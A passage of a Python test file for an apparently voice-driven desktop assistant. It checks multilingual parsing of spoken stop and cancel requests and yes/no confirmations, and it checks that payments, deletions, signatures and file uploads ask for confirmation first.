            goal = j.loads(re.findall(r'(?:Goal: |goal is really: )("(?:[^"\\]|\\.)*")', text)[0]); b.dropped = False
            for line in [dict(do="click", id=1, goal=goal)] * (20 if "form" in goal else words.has_order(goal)) + [dict(do="answer", say="It is " + goal)]:
                time.sleep(.3)
                if b.dropped: break
                feed(j.dumps(line) + "\n")
            return dict(final="", text="")
        def drop(b): b.dropped = True; return True
        def gone(b): return False
    w = Fake(at=dict(window_id=1), read=lambda: None, rows={}, text="", describe=lambda: "A window.", title="", app="x.exe"); l = L.TerpPilot(None, Brain(), lambda *a: False)
    l.act, l.reflex, l.pointed, l.roll = lambda step, w, *_: (l.check(), pressed_.append((step["goal"], time.perf_counter()))), lambda *a, **k: None, lambda g: "", s.terppilot.roll
    s.terppilot, s.desktop, s.tell = l, Fake(describe=lambda w: "", current=lambda: w, has=lambda n: False), told.append; return s, pressed_, told
def order_is_pressed_once_with_the_real_planner():
    def one(first, then):
        s, pressed_, told = planned(); spoken(s, (0, first), (2.5, then)); settle(1.2); return len(pressed_) == 1 and any(then.rstrip("?.") in t for t in told) or (pressed_, told)
    return together(PAIRS[:3], one)
FORM = "Fill in the whole form with the customer details."
def cancel_reaches_the_real_planner():
    s, pressed_, _ = planned(); end = spoken(s, (0, FORM), (1.5, "Cancel that and add an order for a lamp.")); time.sleep(1.2); old = [t - end for g, t in pressed_ if g == FORM]
    return len(old) > 3 and max(old) < .5 and [g for g, _ in pressed_[len(old):]] == ["add an order for a lamp."]
def new_order_ends_the_old_one():
    """"Cancel that and go home" while it works: the old request ends, the new one runs once, and nobody writes its words down in time to end that one as well."""
    def timely(halt, begun, ears, lag):
        return halt < (.5 if ears else lag + .3) and begun < (1 if ears else lag + 1.5)

    # The same 320 ms stall is harmless before delivery, never afterwards.
    for ears, lag in ((True, 1.4), (False, .5)):
        due = 10 + (.25 if ears else lag)
        late = due + .32
        for ready, earlier, want in ((10, False, True), (late, False, False), (10, True, False)):
            end = stop_origin(10, due, ready, late, earlier)
            if timely(late + .01 - end, late + .03 - end, ears, lag) != want:
                return False
        end = stop_origin(10, due, 10, late, False)
        if timely(late + .32 - end, late + .34 - end, ears, lag) or timely(late + .01 - end, late + 1.6 - end, ears, lag):
            return False

    def one(text, want, ears, lag):
        s, did = working(); s.speaking = False; end = spoken(s, (0, FORM), (1.5, text), ears=ears, lag=lag, time_stop=True); time.sleep(1.6); ran = [words.clean(g) for g, _ in did]
        halt = next((t for g, t in did if g == "stopped"), 99e9) - end; begun = (did or [("", 99e9)])[-1][1] - end
        return ran == [words.clean(FORM), ["stopped"], words.clean(want)] and timely(halt, begun, ears, lag) or (ran, round(halt, 2), round(begun, 2))
    said = (("Cancel that and go to home.", "go to home"), ("Never mind, go back.", "go back"), ("Actually, open the calculator instead.", "open the calculator"), ("No, forget the form. Go to home.", "Go to home."), ("Scratch that, add an order for a lamp.", "add an order for a lamp"))
    return together([(*x, True, lag) for x in said for lag in (.4, .9, 1.4)] + [(*x, False, .5) for x in said], one)
def cancel_and_the_new_order_in_two_breaths():
    def one(gap, closes, new):
        s, did = working("i", takes=3.0); spoken(s, (0, FORM), (1.5, "Cancel that."), (gap, new), closes=closes); time.sleep(1.2); ran = [words.clean(g) for g, _ in did]; return ran == [words.clean(FORM), ["stopped"], words.clean(new)] or ran
    return together([(gap, closes, new) for gap in (.5, 1.2) for closes in (True, False) for new in ("Go to the first tab.", "Print the list.")], one)
def order_without_a_cancel_waits_its_turn():
    def one(text, ears=True):
        s, did = working(takes=4.0); spoken(s, (0, FORM), (1.0, text), ears=ears); early_ = [g for g, _ in did]; settle(3.2); return early_ == [FORM] and [g for g, _ in did][:1] == [FORM] and "stopped" not in [g for g, _ in did] and len(did) == 2 or [g for g, _ in did]
    return together([(x,) for x in ("Go to home.", "Cancel the order for Priya.", "Cancel the order for Priya and go home.", "Stop the music and open my notes.", "Write never mind, go back to bed to Sam.", "Never mind the noise and add a lamp.", "Actually, make it six instead.",
                                    "Actually, tell Sam I come on Friday instead.", "No, delete the lamp order.", "Remind me to cancel that and call Ada.", "Never mind, keep going.")] + [("Never mind, keep going.", False), ("Never mind, don't stop.", False)], one)      # written down word by word, so "never mind, keep" comes first
def cancel_is_told_from_content():
    off, form = words.called_off, FORM
    return (all(off(t, form) is None for t in ("Type never mind.", "Search for never mind by Nirvana.", "Cancel that message to Sam.", "Never mind, keep going.", "Hold on, add the lamp too.", "Stop and think about it.", "Forget my dog's name and open the notes.", "Forget the customer name and add the phone.", "Cancel and delete the order for Priya.", "Stop . the music", "Cancel . My timer", ""))
            and off("Stop. That's the wrong one.", form) == "That's the wrong one." and off("Forget it. What's the weather?", form) == "What's the weather?" and off("Cancel that and", form) == off("Don't do that.", form) == ""
            and off("Cancel that and print the list.", form) == "print the list." and off("Cancel that and tell Sam I come on Friday instead.", form).endswith("Friday instead.") and off("Scratch that, go back.", form, True) is None and off("No, open the notes instead.", form, True) is None)
def stop_said_more_than_once():
    return (all(words.is_stop(t) and words.called_off(t) == "" for t in ("Stop stop stop!", "Cancel that and")) and words.called_off("Stop, stop, stop.") == "" and words.called_off("Cancel that. Stop. Go home.") == "Go home."
            and not words.is_stop("Cancel and") and not words.is_stop("Stop and"))
def cancel_in_a_message_with_the_local_voice():        # he only took a breath, and it is thinking already
    s, did = working(); s.alone, s.voice.hush, s.voice.go_on, s.ears.level, s.ears.peak = True, lambda: None, lambda: None, 1.0, 0.0; s.mode, s.speaking = "", False
    def say(text): now = time.perf_counter(); s.takes_turn(text, now - .3, now)
    say("Write to Sam that"); time.sleep(.5); say("never mind, he can come."); settle(3.5); return [g for g, _ in did] == ["Write to Sam that never mind, he can come."] or print("   ", did)
def cancel_in_a_message_after_a_pause():         # passed on already, and still a message he goes on with
    def one(ears): s, did = working("Sam", takes=12.0); spoken(s, (0, "Write to Sam that"), (2.3, "never mind, he can come"), ears=ears); settle(1.5); return len(did) == 1 or did
    return together([(True,), (False,)], one)
def cancel_in_other_languages():
    import tongue
    try:
        tongue.use("es"); es = [words.called_off(t) for t in ("Cancela todo y abre YouTube", "Olvídalo, abre YouTube.", "abre YouTube y baja")]; tongue.use("de"); return es == ["abre YouTube", "abre YouTube.", None] and words.called_off("Vergiss es und öffne YouTube") == "öffne YouTube"
    finally: tongue.use("en")
def cancel_at_a_question_is_a_no():         # and the new order is no yes to it
    s = fresh(); s.active = "Delete the mat"; t, out = asked(s); says(s, "Delete the standing mat order?"); threading.Timer(.1, lambda: setattr(s, "active", None)).start(); here(s, "Never mind, delete the lamp order."); t.join(2)
    u = fresh(); u.active = "Delete the mat"; t2, out2 = asked(u); part(u, "Cancel that and go"); part(u, "Cancel that and go to home"); t2.join(2); return out == [False] and out2 == [False] and u.terppilot.halted
def his(s):
    """A question is open and was heard, with the voice on this PC. Gives how he says something, and what came of the question."""
    s.alone, s.voice.hush, s.voice.go_on, s.ears.level, s.ears.peak, s.mode, s.speaking, s.stilled = True, lambda: None, lambda: None, 1.0, 0.0, "", False, 0.0
    s.speak = s.told.append; t, out = asked(s); s.told.clear(); s.pending["put"] = time.perf_counter() - 1
    def say(text): now = time.perf_counter(); s.takes_turn(text, now - .3, now)
    return say, out, t
def a_question_of_his_is_no_yes():         # "You sure?" deleted the order
    asks, yes, no = ("You sure?", "You sure", "Uh, you sure about that?", "Wait, are you sure?", "Delete it?", "Send it now?", "Yes?", "Sure?", "Do it?", "Yes, do it, okay?"), ("Yes.", "Sure.", "Thank you, sure.", "Yeah, delete it.", "Do it."), ("No?", "You sure? No!", "Don't send it?", "Wait, no.")
    if wrong := [t for some, want in ((asks, None), (yes, True), (no, False)) for t in some if words.verdict(t) is not want]: return print("   ", wrong)
    def one(text): s = fresh(); t, out = asked(s); says(s, "Delete the standing mat?"); part(s, text); settle(.9); hear(s, text); open_ = not out and bool(s.pending); hear(s, "Yes, do it."); t.join(2); return open_ and out == [True]
    return together([(t,) for t in ("You sure?", "Delete it?", "Sure?")], one)
def half_a_sentence_is_no_yes():         # "Yeah, right" sent the order, and so did the first half of "Yes, and ..."
    open_, yes, no = ("Yeah, right.", "Yeah, I'm fine, thanks.", "Yes, and", "Go ahead and", "Yes, delete one."), ("Yes, send it, thanks.", "Yep, that's fine.", "Yes, right now."), ("Nooo!", "Yes, but not now.")
    if wrong := [t for some, want in ((open_, None), (yes, True), (no, False)) for t in some if words.verdict(t) is not want]: return print("   ", wrong)
    def one(text): s = fresh(); t, out = asked(s); says(s, "Delete the standing mat?"); hear(s, text); left = not out and bool(s.pending); hear(s, "Yes, do it."); t.join(2); return left and out == [True]
    return together([(t,) for t in ("Yeah, right.", "Yes, and", "Yeah, I'm fine, thanks.")], one)
def asked_back_he_hears_the_question_again():         # twice at most: it could be the room that asks
    s = fresh(); say, out, t = his(s); card = s.pending; q = card["question"]
    for count in (1, 2):
        say("You sure?")
        say("Yes, do it.")                  # the new reading has not been heard yet
        if s.told != [q] * count or s.pending is not card or card["put"] or card["done"].is_set():
            return print("   ", s.told, out, card["put"])
        says(s, q)
        if not card["put"]: return print("   not heard", q)
        settle(.65)                         # a .3 s answer, after the echo guard
    say("You sure?")
    again = s.told == [q] * 2 and not out
    say("Yes, do it."); t.join(2)
    return again and out == [True] or print("   ", s.told, out)
def yes_with_a_no_in_it():         # "Sure, why not" was a no
    import tongue
    before, s, wrong = tongue.pick, fresh(), []
    try:
        for c, replies in dict(en=("Yes, no problem", "Yes, no worries at all"), de=("Ja, kein Problem",), es=("Sí, no hay problema",), fr=("Oui, pas de problème ", "Oui, pas de souci"), it=("Sì, non c'è problema",), pt=("Sim, não tem problema", "Sim, não há problema", "Sim, sem problema")).items():
            tongue.use(c)
            wrong += [t + mark for t in replies for mark, want in (("?", None), (".", True)) if s.verdict(dict(what="Press Pay"), t + mark) is not want]
            wrong += [t for t in (replies[0].split(",")[0] + "？", replies[0] + "？") if s.verdict(dict(what="Press Pay"), t) is True]
            if c == "es":
                wrong += [t for t in ("¿Sí", "Sí, ¿no hay problema", "¿Sí, no hay problema", "¿Sí, por qué no?") if s.verdict(dict(what="Press Pay"), t) is not None]
                if not words.verdict("Sí, ¿por qué no?"): return False
            if c == "pt" and not words.verdict("Sim, por que não?"): return False
        tongue.use("el")
        if words.verdict("Ναι;") is not None or words.verdict("Ναι.") is not True: return False
        tongue.use("en")
        wrong += [q for q in ("Yes؟", "Yes, no problem؟", "Yes？", "¿Yes") if words.verdict(q) is True]
        if wrong: return print("   ", wrong)
    finally: tongue.use(before)
    yes, open_, no = ("Sure, why not.", "Yeah, why not?", "Yeah, no problem.", "Yes, no worries.", "Go ahead, why not, man."), ("Why not?", "No problem.", "Okay, why not.", "Yeah? Why not?"), ("No, no problem.", "No. Problem is, it's the wrong one.", "Not sure why not.", "Yes, why not wait.", "Leave it, no problem.")
    wrong = [t for some, want in ((yes, True), (open_, None), (no, False)) for t in some if words.verdict(t) is not want] + [t for t in yes if not words.only_answer(t)] + [t for t in ("Why not?", "Okay, why not?") if words.only_answer(t)]; return not wrong or print("   ", wrong)
def not_quite_a_yes():         # "Yeah, right", "you go ahead" and "yes, just that one" deleted all of it, and "delete it" sent what was to be sent
    yes = ("Yes, that's right.", "Yes, right.", "Do it right now.", "Yeah, I'm sure, do it.", "Thank you, yes.", "Yes and thank you.", "Go ahead and send it.", "Yes, just send it.", "Yeah, just do it.", "Yes, that one.", "Yes, delete this one.", "Go for it, man.", "Definitely, for sure.", "Sure, that's right.", "Yeah, that's fine.")
    open_ = ("Yeah, right.", "Oh yeah, right.", "Sure, right.", "Do it right.", "Yeah, I'm fine, thanks.", "You go ahead.", "You do it.", "You approved that.", "Yes, just this one.", "Yeah, just delete that one.", "Yes, one.", "Yes, for this one.", "Do it for them.", "Yes, send them this.", "Yes, and...", "Yeah, um", "Yes, just", "Yes, and delete that.", "Send it and delete it.", "Sure that's right", "Yes, if Anna agrees.", "No problem, send it to her whenever you like to.")
    no = ("Naw.", "Nevermind.", "Yes, but only the first.", "Yeah, no.", "No, I would like to read all of it before you send anything.", "No I would like to read all of it before you send anything.", "Don't do it before I have had a look at the numbers.", "Uh, no, open the folder with the receipts and read me the newest one.")
    wrong = [t for some, want in ((yes, True), (open_, None), (no, False)) for t in some if words.verdict(t) is not want]
    wrong += [x for x in (("Delete it.", 'Send: "delete nothing"'), ("Yes, send it.", "Delete order Standing mat")) if not words.at_odds(*x)] + [x for x in (("Yes, send it.", 'Post: "gm"'), ("Send it.", 'Send "delete it all" to Sam'), ("Yes, delete it.", "Press OK"), ("Yes.", "Delete order")) if words.at_odds(*x)]
    import tongue
    before, s = tongue.pick, fresh()
    try:
        for c, (send, drop) in dict(de=("Schick es ab", "Ja, lösche es"), es=("Envíala", "Sí, bórralo"), fr=("Envoie-la", "Oui, supprime-le"), it=("Invialo", "Sì, eliminala"), pt=("Pode enviar", "Sim, pode apagar")).items():
            tongue.use(c)
            for what, yes, other in (("Press Send", send, drop), ("Press Delete", drop, send)):
                wrong += [(c, what, x) for x, want in ((yes, True), (other, None), (tongue.ALL[c]["yes"][0], True)) if s.verdict(dict(what=what), x) is not want]
            wrong += [(c, x) for x in (send, drop) if s.verdict(dict(what="Press Pay"), x) is not None]
    finally: tongue.use(before)
    if wrong: return print("   ", wrong)
    def one(text): s = fresh(); t, out = asked(s); says(s, "Delete the standing mat?"); hear(s, text); time.sleep(.3); open_ = not out and bool(s.pending); hear(s, "Yes, do it."); t.join(2); return open_ and out == [True]
    return together([(t,) for t in ("Yeah, right.", "You go ahead.", "Yes, just that one.", "Send it.")], one)
def a_yes_that_names_the_opposite_is_none():         # "はい、消して" (yes, delete it) sent it, and "はい、送って" (yes, send it) deleted it. lab/users_yes_test.py has every language
    import tongue
    before, wrong = tongue.pick, []
    try:
        for c, (send, drop) in dict(ja=("はい、送って。", "はい、消して。"), zh=("好的，发吧", "是的，删掉。"), ru=("Да, отправляй.", "Да, удаляй."), nl=("Ja, stuur maar.", "Ja, verwijder het.")).items():
            tongue.use(c); s, plain = fresh(), tongue.ALL[c]["yes"][0]
            wrong += [(c, what, x) for what, yes, other in (("Press Send", send, drop), ("Press Delete", drop, send)) for x, want in ((yes, True), (other, None), (plain, True)) if s.verdict(dict(what=what), x) is not want]
        tongue.use("bg"); s = fresh()
        for what, other in (('Press "Изпрати"', "Да, изтрий го."), ('Press "Изтрий"', "Да, изпрати го."), ("Clear your notes, 1 thing", "Да, изпрати го.")):
            if s.verdict(dict(what=what), other) is not None:
                wrong.append(("bg", what, other))
        tongue.use("ja"); s = fresh(); t, out = asked(s); says(s, s.pending["question"]); hear(s, "はい、送って。"); time.sleep(.3); open_ = not out and bool(s.pending); hear(s, "はい、消して。"); t.join(2)
    finally: tongue.use(before)
    return not wrong and open_ and out == [True] or print("   ", wrong, open_, out)
def a_question_about_the_same_thing_is_not_ours():         # "Should I keep the standing mat order?" "Yes." deleted it
    mat, post = "Delete order Standing mat", 'Post: "good morning"'
    ours = (("Should I cancel the standing mat order?", mat), ("Did you want me to delete the standing mat order?", mat), ("Should I go ahead and delete it?", mat), ("Should I press Keep changes?", "Press Keep changes"), ("Should I open the link?", "Open link"), ("Shall I just post it?", post))
    other = (("Should I keep the standing mat order?", mat), ("Do you want to keep the standing mat order?", mat), ("Should I not delete the standing mat order?", mat), ("Are you sure you don't want to delete the order?", mat), ("Should I open the standing mat order first?", mat), ("Did you mean the standing mat order?", mat), ("Should I go ahead and check the weather?", mat), ("Should I cancel the post?", post))
    wrong = [x for x in ours if not words.puts(*x)] + [x for x in other if words.puts(*x)]; return not wrong or print("   ", wrong)
def a_question_about_another_button_is_not_ours():         # "Should I press Cancel?" "Yes." bought it
    buy, ok, sam = 'Press "Buy now"', "Press OK: Delete 3 files for good?", 'Send "I will be late" in Message @Sam'
    ours = (("Should I press Buy now?", buy), ("Should I press the blue Buy now button?", buy), ("Buy now is ready. Should I press it?", buy), ("Shall I go ahead and press the button?", buy), ("Should I press okay?", ok), ("Should I press delete?", 'Press "Delete account" in Chrome'),
            ("Should I send Sam that you'll be late?", sam), ("Should I send it to Sam?", sam), ("Should I send the message?", sam), ("Want me to close it?", "Close Notepad without saving"), ("Should I get rid of the standing mat order?", "Delete order Standing mat"), ("Should I place the order?", "Place your order"))
    other = (("Should I press Cancel?", buy), ("Should I press the other button?", buy), ("Should I press Learn more?", buy), ("Press cancel?", buy), ("I'd press Cancel. Should I?", buy), ("Should I open the cart first?", buy), ("Should I add another one?", buy), ("Should I press Cancel?", ok), ("Should I press Cancel?", "Press OK: Cancel the upload?"),
             ("Should I press Cancel order?", "Place your order"), ("Should I press Create account?", 'Press "Delete account" in Chrome'), ("Should I send you the details?", sam), ("Should I send it to Anna?", sam), ("Should I send Sam's photo to you?", "Post: \"gm\""), ("Should I open the cart?", "Open link"), ("Should I cancel your order?", 'Send: "Please cancel your order"'))
    wrong = [x for x in ours if not words.puts(*x)] + [x for x in other if words.puts(*x)] + [x for x in (("Yes, delete it.", buy), ("Yes, delete it.", "Pay $40.00"), ("Yes, buy it.", "Delete file a.txt")) if not words.at_odds(*x)] + [x for x in (("Yes, delete it.", "Delete order Standing mat"), ("Yes, buy it.", "Place your order")) if words.at_odds(*x)]
    if wrong: return print("   ", wrong)
    s = fresh(); t, out = asked(s); s.pending["what"] = "Press Buy now: the total is $49.00"; says(s, "Should I press Cancel?"); hear(s, "Yes."); time.sleep(.3); open_ = not out and bool(s.pending); says(s, "Should I press Buy now?"); hear(s, "Yes, delete it."); time.sleep(.3); open_ = open_ and not out
    hear(s, "Yes, do it."); t.join(2); return open_ and out == [True]
def no_and_what_else_he_says():         # "No, the other one" was a no, and the rest of it was gone
    on = ("No, the other one.", "No, Ben's.", "No, to Anna.", "No, Anna.", "No, I meant the lamp order.", "Not that one, the other one.", "Wait, the blue one.", "No, just open the folder.", "Don't send it to Ben, send it to Anna.", "No, on Friday.", "No, I mean Anna.", "No, row two.", "No, Discord instead.")
    off = ("No.", "No, don't open it.", "No, leave it.", "No, not that one.", "No, I'm on the phone.", "No, that's the wrong one.", "No, I changed my mind.", "No, I want to check first.", "No, in a minute.", "No, she's not here.", "No, don't open it, leave it.", "No, maybe later.", "No thanks.", "No, I mean it.", "No, I'll do it myself instead.", "Sorry, my mistake.")
    if wrong := [t for t in on if not words.instead(t)] + [t for t in off if words.instead(t)]: return print("   ", wrong)
    def one(text, goes): s = fresh(); say, out, t = his(s); say(text); t.join(2); settle(2.2); return out == [False] and [j[1] for j in s.jobs.queue] == [text] * goes
    return together([("No, the other one.", True), ("No, Ben's.", True), ("No, I'm on the phone.", False)], one)
def stop_in_his_own_words():         # "Oh no, stop!", "Actually, stop": the work went on
    off, form = words.called_off, "Put 5 in the quantity of the lamp and save it"
    both = ("Oh no, stop!", "Uh, stop.", "Actually, stop.", "Yeah, stop.", "Sorry, stop.", "All right, stop.", "Oh my god, stop!", "Actually, cancel that.", "Uh, never mind.", "Stop right now.", "Stop doing that.", "Stop what you're doing.", "Can you stop?", "You can stop now.", "I said stop!", "Stop, no no no!", "Hmm, never mind.", "You know what, never mind.", "On second thought, cancel that.", "My bad, stop.")
    runs = ("Can you stop that, please?", "Could you cancel it?", "Cancel this.", "Cancel the whole thing.", "That's wrong, stop!", "Not that one, stop!", "Uh, don't do this.", "Uh, hold on.", "Strike that.", "I take that back.", "Forget what I said.", "Never mind, sorry.", "Cancel that, my mistake.")          # said while nothing runs, these are about what is on the screen
    not_ = ("Uh, stop the music.", "Actually, cancel that meeting.", "Can you stop the timer?", "You can stop by later.", "Oh, don't stop.", "No, wait for it to load, then stop the video.", "Wait for it to load, then stop.", "I can't stop laughing.", "Should I stop?", "I said stop the music.", "Oh, never mind, keep going.", "Right click it.", "Oh no, the other one.", "If it's not working, stop.", "You know what stops me?", "On second thought, stop the video.", "My bad, the second one.", "Never mind the last part.", "Sorry, six.")
    wrong = [t for t in both if not words.is_stop(t) or off(t, form) != ""] + [t for t in runs if words.is_stop(t) or off(t, form) != ""] + [t for t in not_ if words.is_stop(t) or off(t, form) is not None]
    if wrong or off("Oh no, stop! Open the other one.", form) != "Open the other one." or off("Stop, this is wrong.", form) != "this is wrong.": return print("   ", wrong)
    def one(text, want): s = fresh(); s.active = "job"; part(s, text); settle(.9); return bool(s.terppilot.halted) is want
    return together([("Oh no, stop!", True), ("Actually, stop.", True), ("Can you stop that?", True), ("Oh, don't stop.", False)], one)
def stop_said_in_panic():         # "What the hell, stop!" and "Woah, stop!" did not stop it, and "Stop, dammit!" sent "dammit" on as his next request
    off, form = words.called_off, "Put 5 in the quantity of the lamp and save it"
    split = lambda some: some.split("|")
    both = split("What the hell, stop!|Holy shit, stop!|Jesus Christ, stop!|For God's sake, stop!|Goddammit, stop it!|Hmm, stop.|S-stop!|Stopstop!|Woah woah, stop!|Computer, stop.|You know what, never mind.|Listen, stop.|Everybody stop!|Stop whatever you're doing.|You've got to stop.|Abort mission!|Emergency stop!|Oh god, halt!|Stop, okay?|Stop it, will you?|Stop, dammit!|Stop, for God's sake!|Stop! No, don't!|That's enough, stop.|But stop.|Let's stop here.|Stop there.")
    runs = split("What are you doing? Stop!|What are you doing, stop it!|You're doing it wrong, stop.|Wrong! Stop!|There, stop!|No, don't!|No! Don't! Stop!|Quit it!|Quit.|Freeze!|Knock it off!|Cut it out!|Make it stop!|Stop typing!|Stop moving the mouse.|Cancel the task.|Cancel my last request.|Cancel all.|Kill it.|Cancel this, okay?")          # while nothing runs, "quit" is about a program and "cancel the task" about a list
    not_ = split("Don't stop.|Seriously, don't stop.|Holy shit, don't stop.|Stop by the store.|You gotta stop by.|I want you to stop by the store.|Let's stop by the pub.|Let's stop for lunch.|The bus stop.|Where is the bus stop?|Look, stop signs.|Emergency stop button.|Full stop.|Did it stop?|He told me to stop.|I can't stop.|Don't, um, send it.|Cut it out and paste it below.|Cut it out, paste it here.|Quit Chrome.|Quit and reopen Chrome.|Freeze the top row.|Freeze and delete the first row.|Stop typing in all caps.|Stop there and pick up Ben.|Stop whatever is playing.|Cancel all my timers.|Cancel the request from Ben.|Make it stop at ten.|Kill that tab.|Wrong, the other one.|Never mind, okay, keep going.")
    wrong = [t for t in both if not words.is_stop(t) or off(t, form) != ""] + [t for t in runs if words.is_stop(t) or off(t, form) != ""] + [t for t in not_ if words.is_stop(t) or off(t, form) is not None]
    wrong += [t for t in split("Everybody stop!|Stop all.|Cancel it all.") if not words.stops_all(t)] + [t for t in split("Stop, all right?|Cancel all that.") if words.stops_all(t)] + [t for t in runs if words.verdict(t) is True]
    wrong += [t for t in split("Whoa.|Wait, wait.|Oh, there.|Right here.|That'll do.|That is far enough.|Can you stop scrolling?|No, stop scrolling.|Hang on.") if not words.is_enough(t)] + [t for t in split("Don't stop scrolling.|Not there yet.|That's not enough.|Wait for the comments.|Perfect, keep going.|Stop scrolling and open the first one.") if words.is_enough(t)]
    wrong += [t for t in split("Stop, wait, go on to the next page.|Stop, yeah go ahead and delete the first one.|Stop, sorry, continue with the lamp.|Stop now, okay go ahead with the other one.") if not off(t, form)]          # it stops, and what follows is a new wish
    wrong += [t for t in split("Quit it and reopen it.|Kill it and start it again.|Stop. No, don't stop!|Stop, no, actually keep going.|Never mind, okay, keep going.") if off(t, form) is not None]
    if wrong or off("What are you doing? Stop! Go back.", form) != "Go back." or off("Holy shit, stop! Undo that.", form) != "Undo that.": return print("   ", wrong)
    def one(text, want): s = fresh(); s.active = "job"; part(s, text); settle(.9); return bool(s.terppilot.halted) is want
    return together([("What the hell, stop!", True), ("What are you doing? Stop!", True), ("No, don't!", True), ("No, don't stop.", False)], one)
def a_long_warning_in_a_coloured_target_is_heeded():
    import react
    taps, r = [], react.React(Fake(terppilot=Fake(check=lambda: None)))
    r.scene = lambda page: [(50020, "Delete all the photos in this album", (10, 10, 220, 35), None)]
    r.unchanged = r.rest = lambda *a: None
    try: r.press(dict(spot=(120, 25), at=(0, 0, 240, 50)), Fake(tap=lambda *a, **k: taps.append(a)), {}, time.perf_counter())
    except react.Trouble as e: return not taps and "Delete" in str(e)
    return False
def last_buttons_ask_in_every_language():       # before money goes out or something of his is lost. What only opens a form or a list goes on
    import pilot as L
    one = L.TerpPilot(None, None, None)
    def asks(label, role="Button"): return bool(one.risk(dict(do="click", id=1), Fake(rows={1: dict(role=role, label=label, value="")}, app="x", text="", at=dict(window_id=0), read=lambda: None)))
    ask = "Schedule payment|Finish booking|Request to book|Zahlung bestätigen|Überweisung ausführen|Effectuer le virement|Hacer pedido|Fazer Pix|Effettua bonifico|Bestelling plaatsen|Zapłać|Slutför köp|Format disk|Laufwerk formatieren|Diesen PC zurücksetzen|Não guardar|Quitter sans enregistrer|Vaciar papelera"
    ask += "|Sign|Sign the contract|Digitally sign|Sign document|Dokument signieren|Jetzt unterschreiben|Firmar digitalmente|Signer le document|Assinar contrato|Firma ora|Firma il contratto"
    ask += "|Cancel your subscription|Annuler l'abonnement|Annuler mon abonnement"
    free = "Schedule|Make a payment|Payment history|Zahlungsarten|Mes commandes|Ver pedido|Nova transferência|Prenotazioni|Als Tabelle formatieren|Sign in|Sign up|Sign language|Signature settings|Signatures|Cancel|Cancel search|Annuler|Mon abonnement"
    return all(map(asks, ask.split("|"))) and not any(map(asks, free.split("|")))
def only_the_current_request_names_the_attachment():
    import pickers
    goal = "attach the bench plan"
    talk = ["user: attach yesterday's invoice.pdf", "assistant: Done.", "user: " + goal]
    host = Fake(goal=goal, order=words.order(goal, talk), said=goal + " " + " ".join(t for t in talk if t.startswith("user:")))
    picker = pickers.Pickers(host)
    plan = dict(words="bench plan")
    if not picker.his(plan, "bench plan.pdf") or picker.his(plan, "bench plan private.pdf"):
        return False
    if picker.his(dict(words="invoice.pdf", when="yesterday"), "invoice.pdf"):
        return False
    host.goal = "attach the bench plan 2026"       # he went on before the planner finished
    if picker.his(plan, "bench plan.pdf"):
        return False
    host.goal, host.by_phone = goal, True
    if picker.his(plan, "bench plan.pdf"):
        return False
    host.by_phone, host.order, host.said = False, "", ""       # a guest's request
    return not picker.his(plan, "bench plan.pdf")
def a_folder_he_opened_before_is_not_handed_to_a_page():       # some pages take everything that is in it
    import pickers
    from unittest.mock import patch
    def asks(order, *before):
        talk, asked = [*before, "user: " + order], []
        p = pickers.Pickers(Fake(order=words.order(order, talk), said=order + " " + " ".join(t for t in talk if t.startswith("user:")), approve=lambda what, *a: asked.append(what)))
        p.where, p.open, p.place, p.confirm = lambda name: Path("C:/papers"), lambda *a: Fake(at=1), lambda b: "Chrome", lambda *a: None
        with patch.object(pickers, "press", lambda *a: None):
            try: p.folder({"in": "documents"}, None)
            except pickers.Declined: pass
        return bool(asked)
    return (asks("upload my holiday pictures here", "user: open my documents folder", "assistant: Done.") and not asks("upload my documents folder here")
            and not asks("documents", "user: upload a folder here", "assistant: Which folder?") and not asks("try it again", "user: upload my documents folder here", "assistant: The page did not take it."))
def replace_only_the_file_he_agreed_to():
    import pickers
    from unittest.mock import patch
    def answer(name):
        asked, pressed = [], []
        p = pickers.Pickers(Fake(approve=lambda *a: asked.append(a) or False))
        with patch.object(pickers, "u", Fake(IsWindow=lambda h: not pressed)), patch.object(pickers, "question", lambda h: (f"{name} already exists. Do you want to replace it?", {6, 7})), patch.object(pickers, "press", lambda h, n: pressed.append(n)):
            try: p.settle(Fake(kind="save", title="Save As"), 1, "plan", ["plan.txt"])
            except (pickers.Trouble, pickers.Declined): pass
        return pressed, len(asked)
    return answer("plan.txt") == ([6], 0) and all(answer(name) == ([7], 1) for name in ("plan 2.txt", "plan.pdf", "backplan.txt"))
def a_plain_yes_asks_under_a_question_in_every_language():       # "OK" says nothing, the question above it does
    import pilot as L
    one = L.TerpPilot(None, None, None)
    def asks(label, over): return bool(one.risk(dict(do="click", id=1), Fake(rows={1: dict(role="Button", label=label, value="")}, app="x", text="", at=dict(window_id=0), read=lambda: None, around=lambda id: (over, True))))
    ask = "OK: Alles löschen?|Sì: Eliminare tutto?|OK: Eliminare tutto?|Oui: Tout supprimer ?|Tak: Usunąć wszystko?|OK: Smazat vše?|Áno: Odstrániť všetko?|Да: Изтриване на всичко?|Da: Izbrisati sve?|Tamam: Tümü silinsin mi? Tümünü sil?|OK: Διαγραφή όλων;|Igen: Törlés?|Da: Ștergeți tot?|OK: למחוק הכול?|ตกลง: ลบทั้งหมดหรือไม่"
    free = "OK: Willkommen zurück.|Tak: Pokazać wskazówki?|Tamam: Hoş geldiniz.|OK: Vítejte zpět."
    split = lambda x: x.split(": ", 1)
    wrong = [x for x in ask.split("|") if not asks(*split(x))] + [x for x in free.split("|") if asks(*split(x))]
    return not wrong or print("   ", wrong)
def enter_in_a_search_box_asks_in_no_language():      # and in a chat it asks in every one, also when the channel is called search
    import pilot as L
    def asks(label): one = L.TerpPilot(None, None, None); row = dict(role="Edit", label=label, value="hi"); one.typed = label, "hi"; one.spoken = "hi"; return bool(one.risk(dict(do="key", keys="enter"), Fake(rows={1: row}, app="x", text="", title="", term=None, at=dict(window_id=0), recent=lambda: None, read=lambda: Fake(rows={1: row}, cursor=lambda: row), cursor=lambda: row, tap=1, body=[row], url="", lines=lambda r: False, says=lambda r, text="": ("hi", ""))))
    free, ask = "Search|Search messages|Search #general|Suchen|Kommentare durchsuchen|Buscar comentarios|Rechercher|Buscar|Pesquisar|Cerca", "Message #search-team|Nachricht an #suche|Envoyer un message dans #recherche|Mensaje a #buscar|Messaggio a #cerca|Rechercher ou envoyer un message|Buscar o enviar un mensaje|Rechercher ou commenter|Buscar o publicar algo|Antworten auf Suche Wohnung|Kommentar zu Suche Wohnung|Cerca de ti"
    return not any(map(asks, free.split("|"))) and all(map(asks, ask.split("|"))) or print("   ", [(x, asks(x)) for x in (free + "|" + ask).split("|")])
